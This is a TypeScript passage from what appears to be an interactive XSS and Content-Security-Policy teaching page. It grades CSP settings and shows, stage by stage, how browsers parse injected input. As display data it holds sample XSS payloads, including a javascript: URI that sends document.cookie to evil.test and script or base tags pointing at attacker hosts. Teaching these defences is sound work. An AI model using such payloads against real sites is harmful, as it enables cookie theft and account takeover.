        badge.textContent = isEn ? "NO FB" : "无兜底";
        nameWrap.appendChild(badge);
      }
      tdName.appendChild(nameWrap);
      tr.appendChild(tdName);

      const own = state[dir.id];
      const inheritedSet = own.size === 0 && dir.fallback ? state["default-src"] : null;

      for (const src of CSP_SOURCES) {
        const td = document.createElement("td");
        const btn = document.createElement("button");
        btn.type = "button";
        const isActive = own.has(src.id);
        const isInherited = !isActive && Boolean(inheritedSet?.has(src.id));

        let cls = "vx-matrix-cell";
        if (isActive) {
          const effectiveSafe =
            src.id === "https://cdn.jsdelivr.net" && own.has("'strict-dynamic'") ? "on-struct" : `on-${src.risk}`;
          cls += ` ${effectiveSafe}`;
        } else if (isInherited) {
          cls += " inherited";
        }
        btn.className = cls;
        btn.textContent = isActive ? "ON" : isInherited ? (isEn ? "INH" : "继承") : "·";
        btn.title = `${dir.id} ${src.id}`;

        btn.addEventListener(
          "click",
          () => {
            presetBar!.querySelectorAll(".vx-preset-btn").forEach((b) => b.classList.remove("active"));
            if (own.has(src.id)) {
              own.delete(src.id);
            } else {
              if (src.id === "'none'") own.clear();
              else own.delete("'none'");
              own.add(src.id);
            }
            renderMatrix();
          },
          { signal },
        );

        td.appendChild(btn);
        tr.appendChild(td);
      }
      gridBody!.appendChild(tr);
    }

    const parts: string[] = [];
    for (const dir of CSP_DIRS) {
      if (state[dir.id].size > 0) parts.push(`${dir.id} ${Array.from(state[dir.id]).join(" ")}`);
    }
    headerOut!.textContent =
      parts.length > 0
        ? `Content-Security-Policy: ${parts.join("; ")}`
        : isEn
          ? "(No Content-Security-Policy header sent — all script origins and exfiltration channels open)"
          : "（未下发 Content-Security-Policy 响应头 — 浏览器允许任意来源执行与外带）";

    const scriptEff = effectiveSources("script-src", true);
    const objEff = effectiveSources("object-src", true);
    const baseEff = effectiveSources("base-uri", false);
    const connEff = effectiveSources("connect-src", true);
    const imgEff = effectiveSources("img-src", true);

    const hasNonceOrHash = Boolean(scriptEff && (scriptEff.has("'nonce-8f3a9c'") || scriptEff.has("'sha256-x8f...'")));
    const hasStrictDynamic = Boolean(scriptEff?.has("'strict-dynamic'"));
    const inlineAllowed =
      !scriptEff || (!scriptEff.has("'none'") && scriptEff.has("'unsafe-inline'") && !hasNonceOrHash);
    const cdnBypassable =
      !scriptEff || (!scriptEff.has("'none'") && scriptEff.has("https://cdn.jsdelivr.net") && !hasStrictDynamic);
    const baseHijackable =
      !baseEff ||
      (!baseEff.has("'none'") && !baseEff.has("'self'") && baseEff.size === 0) ||
      Boolean(baseEff?.has("https://cdn.jsdelivr.net"));
    const evalAllowed = !scriptEff || (!scriptEff.has("'none'") && scriptEff.has("'unsafe-eval'"));
    const objectAllowed =
      !objEff || (!objEff.has("'none'") && (objEff.has("'unsafe-inline'") || objEff.has("https://cdn.jsdelivr.net")));
    const exfilAllowed =
      !connEff || !imgEff || connEff.has("https://cdn.jsdelivr.net") || imgEff.has("https://cdn.jsdelivr.net");

    const probes = [
      {
        name: "01 · 内联脚本与事件 (<img onerror=...>)",
        blocked: !inlineAllowed,
        detail: !inlineAllowed
          ? "已拦截：未授权无暗号内联脚本与事件处理器被浏览器拒执"
          : "被击穿：允许内联执行，<img onerror=alert(1)> 直接运行",
      },
      {
        name: "02 · 公共 CDN / JSONP 借道加载",
        blocked: !cdnBypassable,
        detail: !cdnBypassable
          ? hasStrictDynamic && scriptEff?.has("https://cdn.jsdelivr.net")
            ? "已拦截：strict-dynamic 自动屏蔽了脆弱的 CDN 域名白名单"
            : "已拦截：外部公共 CDN 仓库脚本无法获得信任"
          : '被击穿：可注入 <script src="https://cdn.jsdelivr.net/gh/attacker/repo/1.js">',
      },
      {
        name: "03 · <base> 标签相对路径劫持",
        blocked: !baseHijackable,
        detail: !baseHijackable
          ? "已拦截：base-uri 已显式锁死，无法篡改相对路径基准"
          : '被击穿：base-uri 不受 default-src 兜底！注入 <base href="https://evil.test/"> 可劫持相对路径脚本',
      },
      {
        name: "04 · 字符串动态求值 (eval / Function)",
        blocked: !evalAllowed,
        detail: !evalAllowed ? "已拦截：禁止将字符串送入 eval / Function 编译" : "被击穿：开启了 unsafe-eval",
      },
      {
        name: "05 · 插件容器执行 (<object> / <embed>)",
        blocked: Boolean(objEff && (objEff.has("'none'") || (!objectAllowed && objEff.has("'self'")))),
        detail: objEff?.has("'none'")
          ? "已拦截：object-src 'none' 彻底封死了插件容器"
          : "建议显式设置 object-src 'none'",
      },
      {
        name: "06 · Fetch / Image 跨站数据外带",
        blocked: !exfilAllowed && Boolean(connEff?.has("'self'") || connEff?.has("'none'")),
        detail:
          !exfilAllowed && Boolean(connEff?.has("'self'") || connEff?.has("'none'"))
            ? "已收敛：connect-src 与 img-src 仅限同源，阻断静默请求外传"
            : "可外带：未严格收敛外联源，恶意脚本可静默回传凭据",
      },
    ];

    probesWrap!.textContent = "";
    let blockedCount = 0;
    for (const pr of probes) {
      if (pr.blocked) blockedCount++;
      const card = document.createElement("div");
      card.className = `vx-probe-card ${pr.blocked ? "blocked" : "bypassed"}`;
      const top = document.createElement("div");
      top.className = "vx-probe-top";
      const nm = document.createElement("span");
      nm.className = "vx-probe-name";
      nm.textContent = pr.name;
      const st = document.createElement("span");
      st.className = "vx-probe-status";
      st.textContent = pr.blocked ? "BLOCKED" : "BYPASSED";
      top.append(nm, st);

      const desc = document.createElement("div");
      desc.className = "vx-probe-desc";
      desc.textContent = pr.detail;
      card.append(top, desc);
      probesWrap!.appendChild(card);
    }

    if (blockedCount === 6 && objEff?.has("'none'")) {
      gradePill!.className = "vx-grade-pill grade-good";
      gradePill!.textContent = "A+ · Strict";
    } else if (blockedCount >= 4 && !inlineAllowed && !cdnBypassable) {
      gradePill!.className = "vx-grade-pill grade-warn";
      gradePill!.textContent = "B · Partial";
    } else {
      gradePill!.className = "vx-grade-pill grade-bad";
      gradePill!.textContent = parts.length === 0 ? "F · None" : "D · Bypassable";
    }
  }

  presetBar.textContent = "";
  Object.entries(CSP_PRESETS).forEach(([key, spec]) => {
    const b = document.createElement("button");
    b.type = "button";
    b.className = "vx-preset-btn";
    b.dataset.preset = key;
    b.textContent = isEn ? spec.en : spec.zh;
    b.addEventListener("click", () => loadPreset(key), { signal });
    presetBar.appendChild(b);
  });

  copyBtn?.addEventListener(
    "click",
    async () => {
      try {
        await navigator.clipboard.writeText(headerOut.textContent ?? "");
        const prev = copyBtn.textContent;
        copyBtn.textContent = isEn ? "Copied" : "已复制";
        window.setTimeout(() => {
          copyBtn.textContent = prev;
        }, 1400);
      } catch {
        /* Clipboard unavailable */
      }
    },
    { signal },
  );

  loadPreset("strict");
}

/* ---------- Workbench 2: 4-Layer Parser X-Ray ---------- */
const XRAY_SCENARIOS: Record<
  string,
  { presets: Array<{ label: string; val: string }>; defenses: Array<{ id: string; label: string; checked: boolean }> }
> = {
  "1": {
    presets: [
      { label: "<img onerror> 载荷", val: "<img src=x onerror=alert(1)>" },
      { label: "<svg onload> 载荷", val: "<svg onload=alert(document.domain)>" },
      { label: "正常业务文本", val: "Hello <Security> & Friends" },
    ],
    defenses: [{ id: "escapeHtml", label: "启用 HTML 实体转义（或 React {x} / Vue {{x}} 默认绑定）", checked: false }],
  },
  "2a": {
    presets: [
      { label: "双引号越狱造事件", val: '" autofocus onfocus=alert(1) x="' },
      { label: "悬停事件越狱", val: 'test" onmouseover="alert(1)' },
    ],
    defenses: [
      { id: "onlyAngles", label: "仅过滤尖括号 < >（常见错误防法）", checked: true },
      { id: "escapeQuote", label: '启用属性值引号转义 (" -> &quot;)', checked: false },
    ],
  },
  "2c": {
    presets: [
      { label: "javascript: 伪协议", val: "javascript:alert(1)" },
      { label: "大小写混淆伪协议", val: "JaVaScRiPt:fetch('//evil.test?c='+document.cookie)" },
      { label: "正常 HTTPS 链接", val: "https://www.bx33661.com" },
    ],
    defenses: [
      { id: "escapeEntities", label: "启用全套 HTML 特殊字符转义 (< > ' \")", checked: true },
      { id: "allowlistUrl", label: "强制解析 URL 并执行 http: / https: 协议白名单", checked: false },
    ],
  },
  "3": {
    presets: [
      { label: "&#x27; 十六进制实体复活单引号", val: "&#x27;); alert(1); //" },
      { label: "&#39; 十进制实体复活单引号", val: "&#39;); alert(1); //" },
      { label: "直接输入字面单引号", val: "'); alert(1); //" },
    ],
    defenses: [
      { id: "wafQuote", label: "WAF / 后端黑名单拦截字面单引号 ' 与 <>", checked: true },
      { id: "datasetIso", label: "废除内联 onclick 拼接，改用 data-name + dataset 读取", checked: false },
    ],
  },
  "4": {
    presets: [
      { label: "富文本夹带恶意事件", val: "<strong>公告</strong><img src=x onerror=alert(1)>" },
      { label: "DOM Clobbering 覆盖配置", val: '<a id="APP_CONFIG" href="https://evil.test/x.js"></a>' },
    ],
    defenses: [
      { id: "purify", label: "接入 DOMPurify 严格白名单清洗（含防 Clobbering 隔离）", checked: false },
      { id: "trustedTypes", label: "开启 Trusted Types 引擎级强类型门禁", checked: false },
      { id: "nonceCsp", label: "部署 Strict Nonce CSP 兜底门禁", checked: false },
    ],
  },
};

function htmlEncode(s: string): string {
  return s
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#x27;");
}

function decodeEntities(s: string): string {
  return s
    .replace(/&#x([0-9a-fA-F]+);?/g, (_, hex: string) => String.fromCodePoint(parseInt(hex, 16)))
    .replace(/&#(\d+);?/g, (_, dec: string) => String.fromCodePoint(parseInt(dec, 10)))
    .replace(/&quot;/g, '"')
    .replace(/&apos;/g, "'")
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&amp;/g, "&");
}

function mountXrayWorkbench(signal: AbortSignal): void {
  const tabWrap = document.getElementById("vx-xray-tabs");
  const presetWrap = document.getElementById("vx-xray-presets");
  const inputEl = document.getElementById("vx-xray-input") as HTMLInputElement | null;
  const togglesWrap = document.getElementById("vx-xray-toggles");
  const cardsWrap = document.getElementById("vx-xray-cards");
  const verdictEl = document.getElementById("vx-xray-verdict");
  if (!tabWrap || !presetWrap || !inputEl || !togglesWrap || !cardsWrap || !verdictEl) return;

  let currentKey = "1";

  function evaluate(): void {
    const raw = inputEl!.value;
    const defs: Record<string, boolean> = {};
    togglesWrap!.querySelectorAll<HTMLInputElement>("input[type='checkbox']").forEach((cb) => {
      if (cb.dataset.def) defs[cb.dataset.def] = cb.checked;
    });

    let stages: Array<[string, string]> = [];
    let safe = false;
    let msg = "";

    if (currentKey === "1") {
      const rendered = defs.escapeHtml ? htmlEncode(raw) : raw;
      const injected = !defs.escapeHtml && /<[a-zA-Z!/]/.test(raw);
      stages = [
        ["01 · HTML 响应流", `<div>${rendered}</div>`],
        [
          "02 · HTML5 词法状态机",
          injected
            ? "检测到裸 '<' -> 切入 TAG_OPEN_STATE 构造新元素节点"
            : "保持 DATA_STATE -> 全部字符归入 #text 节点",
        ],
        ["03 · DOM 树落盘结果", injected ? "新增恶意 Element 节点并触发事件执行" : `纯文本展示: "${raw}"`],
      ];
      safe = !injected;
      msg = safe
        ? "安全：尖括号已被实体编码拆解，浏览器全程停留在纯文本数据状态。"
        : "第一层失守：未转义的尖括号在 HTML 正文中平地造出了新标签！";
    } else if (currentKey === "2a") {
      let out = defs.onlyAngles ? raw.replace(/[<>]/g, "") : raw;
      if (defs.escapeQuote) out = out.replace(/"/g, "&quot;");
      const escaped = !defs.escapeQuote && out.includes('"');
      stages = [
        ["01 · 属性拼接结果", `<input value="${out}">`],
        [
          "02 · 属性边界扫描",
          escaped ? '遇到未转义双引号 " -> 提前退出属性值状态，进入标签属性走廊' : "引号边界完整，未逃出 value 属性",
        ],
        [
          "03 · 执行判定",
          escaped && /\bon[a-z]+\s*=/i.test(out)
            ? "成功挂载内联事件属性（如 onfocus）并触发 JS"
            : escaped
              ? "属性已越界，随时可挂载事件处理器"
              : "0 次恶意执行",
        ],
      ];
      safe = !escaped;
      msg = safe
        ? "安全：引号转义锁死了属性房间边界。"
        : "第二层属性越狱：『仅过滤尖括号』对属性内的引号逃逸完全无效！";
    } else if (currentKey === "2c") {
      const encoded = defs.escapeEntities ? htmlEncode(raw) : raw;
      const clean = raw.trim();
      const dangerousScheme = /^(?:javascript|data|vbscript)\s*:/i.test(clean);
      const allowlisted = /^https?:\/\//i.test(clean);
      const blocked = defs.allowlistUrl && !allowlisted;
      const hit = !blocked && dangerousScheme;
      stages = [
        ["01 · 模板输出后", `<a href="${blocked ? "about:blank#blocked" : encoded}">链接</a>`],
        [
          "02 · URL 协议路由器",
          blocked
            ? "白名单拦截：非 http/https 协议，已降级为空白安全地址"
            : dangerousScheme
              ? "识别到 javascript: 协议头（字符转义对此毫无作用）"
              : "常规网络协议跳转",
        ],
        ["03 · 点击动作结果", hit ? "点击瞬间将冒号后载荷直接移交 JS 引擎执行" : "安全（无脚本执行）"],
      ];
      safe = !hit;
      msg = safe
        ? "安全：URL 协议白名单校验切断了伪协议执行通道。"
        : "第二层伪协议触发：javascript:alert(1) 不含任何特殊符号，一切字符转义均告失效！";
    } else if (currentKey === "3") {
      const blockedByWaf = defs.wafQuote && /['"<>]/.test(raw);
      if (defs.datasetIso) {
        const enc = htmlEncode(raw);
        stages = [
          ["01 · 纯数据属性输出", `<button data-name="${enc}">`],
          ["02 · HTML 实体解码后", `btn.dataset.name === ${JSON.stringify(decodeEntities(enc))}`],
          ["03 · 事件监听传参", "addEventListener('click', () => greet(btn.dataset.name)) // 纯字符串传参"],
        ];
        safe = true;
        msg = "安全：dataset 将数据彻底隔离在字符串内存槽，切断了 HTML -> JS 双解析器接力。";
      } else if (blockedByWaf) {
        stages = [
          ["01 · 边界黑名单检查", "检测到字面单引号或尖括号 -> 请求被 WAF 拦截"],
          ["02 · HTML 属性解析", "（未到达）"],
          ["03 · JS 引擎解析", "（点击上方预设『&#x27; 十六进制实体复活单引号』观察绕过！）"],
        ];
        safe = true;
        msg = "字面单引号被拦住了，但这种黑名单一旦遇到 HTML 实体编码就会瞬间破防。";
      } else {
        const htmlDecoded = decodeEntities(raw);
        const broke = htmlDecoded.includes("'");
        stages = [
          ["01 · 绕过单引号过滤", `onclick="greet('${raw}')"  (无字面单引号，顺利放行)`],
          ["02 · 第一棒 HTML 自动解码", `内存属性值变为: greet('${htmlDecoded}')`],
          ["03 · 第二棒 JS 引擎编译", broke ? "复活的单引号闭合了字符串，后续注入代码直接执行！" : "未闭合单引号"],
        ];
        safe = !broke;
        msg = safe
          ? "当前输入未闭合单引号。"
          : "第三层解码接力破防：&#x27; 躲过过滤器后被 HTML 解析器自动还原为真单引号！请勾选『改用 dataset』根治。";
      }
    } else {
      const hasExec = /onerror|onload|<script/i.test(raw);
      const hasClobber = /\bid\s*=\s*["']?APP_CONFIG/i.test(raw);
      if (defs.trustedTypes && !defs.purify) {
        stages = [
          ["01 · 危险出口调用", "container.innerHTML = untrustedString;"],
          ["02 · Trusted Types 门禁", "TypeError: This document requires 'TrustedHTML' assignment"],
          ["03 · 最终执行结果", "浏览器引擎层直接阻断赋值，0 次解析与执行"],
        ];
        safe = true;
        msg = "安全：Trusted Types 强制禁止裸字符串进入 innerHTML。";
      } else {
        const sanitized = defs.purify;
        const cspBlocks = !sanitized && (hasExec || hasClobber) && defs.nonceCsp;
        const exploited = !sanitized && (hasExec || hasClobber) && !cspBlocks;
        stages = [
          [
            "01 · DOMPurify 消毒",
            sanitized ? "已剥离恶意事件与命名属性冲突，签发 TrustedHTML" : `未清洗直接写入 DOM: ${raw}`,
          ],
          [
            "02 · Strict Nonce CSP",
            cspBlocks
              ? "拦截：注入节点或被污染的动态脚本缺少当次合法 Nonce 暗号"
              : defs.nonceCsp
                ? "CSP Nonce 门禁值守中"
                : "未开启严格 CSP",
          ],
          [
            "03 · 最终执行结果",
            exploited
              ? hasClobber
                ? "window.APP_CONFIG 被篡改，官方脚本加载恶意模块！"
                : "DOM XSS 在客户端成功触发！"
              : "0 次恶意执行",
          ],
        ];
        safe = !exploited;
        msg = safe
          ? "安全：DOMPurify 清洗、Trusted Types 与 Nonce CSP 形成了完整闭环。"
          : "第四层失守：前端危险出口或全局变量被污染！开启上方现代纵深防线查看拦截点。";
      }
    }

    cardsWrap!.textContent = "";
    for (const [tag, code] of stages) {
      const card = document.createElement("div");
      card.className = "vx-xray-stage";
      const t = document.createElement("span");
      t.className = "vx-xray-stage-tag";
      t.textContent = tag;
      const c = document.createElement("div");
      c.className = "vx-xray-stage-code";
      c.textContent = code;
      card.append(t, c);
      cardsWrap!.appendChild(card);
    }

    verdictEl!.className = `vx-verdict-banner ${safe ? "safe" : "danger"}`;
    verdictEl!.textContent = msg;
  }

  function switchLayer(key: string): void {
    currentKey = key;
    const cfg = XRAY_SCENARIOS[key];
    if (!cfg) return;

    presetWrap!.textContent = "";
    cfg.presets.forEach((p, i) => {
      const b = document.createElement("button");
      b.type = "button";
      b.className = "vx-preset-btn";
      b.textContent = p.label;
      b.addEventListener(
        "click",
        () => {
          inputEl!.value = p.val;
          evaluate();
        },
        { signal },
      );
      presetWrap!.appendChild(b);
      if (i === 0) inputEl!.value = p.val;
    });

    togglesWrap!.textContent = "";
    for (const d of cfg.defenses) {
      const lbl = document.createElement("label");
      lbl.className = "vx-toggle-lbl";
      const cb = document.createElement("input");
      cb.type = "checkbox";
      cb.checked = d.checked;
      cb.dataset.def = d.id;
      cb.addEventListener("change", evaluate, { signal });
      const sp = document.createElement("span");
      sp.textContent = d.label;
      lbl.append(cb, sp);
      togglesWrap!.appendChild(lbl);
    }

    evaluate();
  }

  tabWrap.querySelectorAll<HTMLButtonElement>("[data-xray-tab]").forEach((btn) => {
    btn.addEventListener(
      "click",
      () => {
        tabWrap.querySelectorAll("[data-xray-tab]").forEach((x) => x.classList.remove("active"));
        btn.classList.add("active");
        if (btn.dataset.xrayTab) switchLayer(btn.dataset.xrayTab);
      },
      { signal },
    );
  });

  inputEl.addEventListener("input", evaluate, { signal });
  switchLayer("1");
}

/* ==========================================================================
   MASTER ASTRO PAGE LIFECYCLE MOUNT
   ========================================================================== */
onAstroPage((signal) => {
  const c1 = document.getElementById("vx-canvas-1") as HTMLCanvasElement | null;
  const c2 = document.getElementById("vx-canvas-2") as HTMLCanvasElement | null;
  const c3 = document.getElementById("vx-canvas-3") as HTMLCanvasElement | null;
  const c4 = document.getElementById("vx-canvas-4") as HTMLCanvasElement | null;
  const c5 = document.getElementById("vx-canvas-5") as HTMLCanvasElement | null;
  if (!c1 || !c2 || !c3 || !c4 || !c5) return;

  const isEn = document.documentElement.lang === "en";
  const canvases = [c1, c2, c3, c4, c5];
  const ctxs = canvases.map((c) => c.getContext("2d")!);
  const hitMaps: HitRegion[][] = [[], [], [], [], []];

  function resizeCanvases(): void {
    const dpr = Math.min(window.devicePixelRatio || 1, 2.5);
    for (let i = 0; i < canvases.length; i++) {
      canvases[i].width = Math.round(LOGICAL_W * dpr);
      canvases[i].height = Math.round(LOGICAL_H * dpr);
      ctxs[i].setTransform(dpr, 0, 0, dpr, 0, 0);
    }
  }
  resizeCanvases();
  window.addEventListener("resize", resizeCanvases, { signal, passive: true });

  // Canvas Hover Tooltips
  canvases.forEach((cv, idx) => {
    const tipEl = cv.parentElement?.querySelector<HTMLElement>(".vx-canvas-tooltip");
    if (!tipEl) return;
    cv.addEventListener(
      "mousemove",
      (ev) => {
        const rect = cv.getBoundingClientRect();
        const lx = ((ev.clientX - rect.left) / rect.width) * LOGICAL_W;
        const ly = ((ev.clientY - rect.top) / rect.height) * LOGICAL_H;
        const found = hitMaps[idx].find((h) => lx >= h.x && lx <= h.x + h.w && ly >= h.y && ly <= h.y + h.h);
        if (found) {
          tipEl.textContent = found.tip;
          tipEl.style.left = `${ev.clientX - rect.left}px`;
          tipEl.style.top = `${ev.clientY - rect.top}px`;
          tipEl.style.opacity = "1";
        } else {
          tipEl.style.opacity = "0";
        }
      },
      { signal, passive: true },
    );
    cv.addEventListener(
      "mouseleave",
      () => {
        tipEl.style.opacity = "0";
      },
      { signal, passive: true },
    );
  });

  // Slow-Mo & Pause Controls
  let slowMo = false;
  let paused = false;
  document.querySelectorAll<HTMLButtonElement>("[data-vx-slow]").forEach((btn) => {
    btn.addEventListener(
      "click",
      () => {
        slowMo = !slowMo;
        document.querySelectorAll("[data-vx-slow]").forEach((b) => b.classList.toggle("active", slowMo));
      },
      { signal },
    );
  });
  document.querySelectorAll<HTMLButtonElement>("[data-vx-pause]").forEach((btn) => {
    btn.addEventListener(
      "click",
      () => {
        paused = !paused;
        document.querySelectorAll("[data-vx-pause]").forEach((b) => {
          b.classList.toggle("active", paused);
          b.textContent = paused ? (isEn ? "Resume" : "继续") : isEn ? "Pause" : "暂停";
        });
      },
      { signal },
    );
  });

  const steps = Array.from(document.querySelectorAll<HTMLElement>(".vx-step[data-step]"));
  const pAct1 = createParticles(144);
  const pAct5 = createParticles(48);
  const s1Gauges = { left: 0, right: 0 };
  const s2Alphas: [number, number, number] = [1, 1, 1];
  const treeStats = { processed: 240 };

  let activeStep = -1;
  const stageSteps = [0, 5, 10, 14, 18];
  let pal = getPalette();

  function updateStageHud(step: number): void {
    const meta = STEP_HUD[step];
    if (!meta) return;
    const kEl = document.getElementById(`vx-kicker-${meta.stage}`);
    const mEl = document.getElementById(`vx-metric-${meta.stage}`);
    if (kEl) kEl.textContent = meta.kicker;
    if (mEl) {
      const textSpan = mEl.querySelector("span:last-child");
      if (textSpan) textSpan.textContent = meta.metric;
      mEl.style.color =
        meta.tone === "green"
          ? pal.greenHex
          : meta.tone === "red"
            ? pal.redHex
            : meta.tone === "amber"
              ? pal.amberHex
              : pal.blueHex;
    }
  }

  function applyStep(idx: number): void {
    if (idx === activeStep) return;
    activeStep = idx;
    steps.forEach((el) => el.classList.toggle("active", Number(el.dataset.step) === idx));

    if (idx <= 4) {
      stageSteps[0] = idx;
      assignAct1Targets(pAct1, idx, pal);
    } else if (idx <= 9) {
      stageSteps[1] = idx;
    } else if (idx <= 13) {
      stageSteps[2] = idx;
    } else if (idx <= 17) {
      stageSteps[3] = idx;
    } else {
      stageSteps[4] = idx;
    }
    updateStageHud(idx);
  }

  const themeObs = new MutationObserver(() => {
    pal = getPalette();
    assignAct1Targets(pAct1, stageSteps[0], pal);
    for (const s of stageSteps) updateStageHud(s);
  });
  themeObs.observe(document.documentElement, { attributes: true, attributeFilter: ["data-theme"] });
  signal.addEventListener("abort", () => themeObs.disconnect(), { once: true });

  const detectStep = () => {
    const triggerY = window.innerHeight * 0.45;
    let best = Math.max(0, activeStep);
    let bestDist = Number.POSITIVE_INFINITY;
    for (const el of steps) {
      const r = el.getBoundingClientRect();
      if (r.top <= triggerY + 200 && r.bottom >= triggerY - 240) {
        const mid = (r.top + r.bottom) * 0.5;
        const d = Math.abs(mid - triggerY);
        if (d < bestDist) {
          bestDist = d;
          best = Number(el.dataset.step ?? 0);
        }
      }
    }
    applyStep(best);
  };

  onViewportScroll(signal, detectStep);
  [0, 5, 10, 14, 18].forEach(updateStageHud);
  applyStep(0);
  detectStep();

  mountCspMatrixWorkbench(signal, isEn);
  mountXrayWorkbench(signal);

  const reducedMotionQuery = window.matchMedia("(prefers-reduced-motion: reduce)");
  let clock = 0;
  let lastNow = performance.now();
  let rafId = 0;

  function frame(now: number): void {
    if (signal.aborted) return;
    const rawDt = Math.min(0.05, (now - lastNow) / 1000);
    lastNow = now;
    const reduced = reducedMotionQuery.matches;
    const effDt = paused ? 0 : rawDt * (slowMo ? 0.35 : 1) * (reduced ? 0.2 : 1);
    clock += effDt;

    stepParticlesPhysics(pAct1, rawDt, reduced);
    const targetLeft = stageSteps[0] === 4 ? 0.28 : 0;
    const targetRight = stageSteps[0] === 4 ? 0.72 : 0;
    s1Gauges.left += (targetLeft - s1Gauges.left) * Math.min(1, rawDt * 6);
    s1Gauges.right += (targetRight - s1Gauges.right) * Math.min(1, rawDt * 6);

    const s2 = stageSteps[1];
    const tA0 = s2 === 5 || s2 === 6 || s2 === 9 ? 1 : 0.25;
    const tA1 = s2 === 5 || s2 === 7 || s2 === 9 ? 1 : 0.25;
    const tA2 = s2 === 5 || s2 === 8 || s2 === 9 ? 1 : 0.25;
    s2Alphas[0] += (tA0 - s2Alphas[0]) * Math.min(1, rawDt * 7);
    s2Alphas[1] += (tA1 - s2Alphas[1]) * Math.min(1, rawDt * 7);
    s2Alphas[2] += (tA2 - s2Alphas[2]) * Math.min(1, rawDt * 7);

    const vh = window.innerHeight;
    const vis = (el: HTMLCanvasElement) => {
      const b = el.getBoundingClientRect();
      return b.bottom > -80 && b.top < vh + 80;
    };

    if (vis(c1!)) renderStage1(ctxs[0], stageSteps[0], clock, pAct1, pal, s1Gauges, hitMaps[0]);
    if (vis(c2!)) renderStage2(ctxs[1], stageSteps[1], clock, s2Alphas, pal);
    if (vis(c3!)) renderStage3(ctxs[2], stageSteps[2], clock, pal, hitMaps[2]);
    if (vis(c4!)) renderStage4(ctxs[3], stageSteps[3], clock, pal);
    if (vis(c5!)) renderStage5(ctxs[4], stageSteps[4], clock, effDt, pAct5, pal, hitMaps[4], treeStats);

    rafId = requestAnimationFrame(frame);
  }

  rafId = requestAnimationFrame(frame);
  signal.addEventListener("abort", () => cancelAnimationFrame(rafId), { once: true });
});
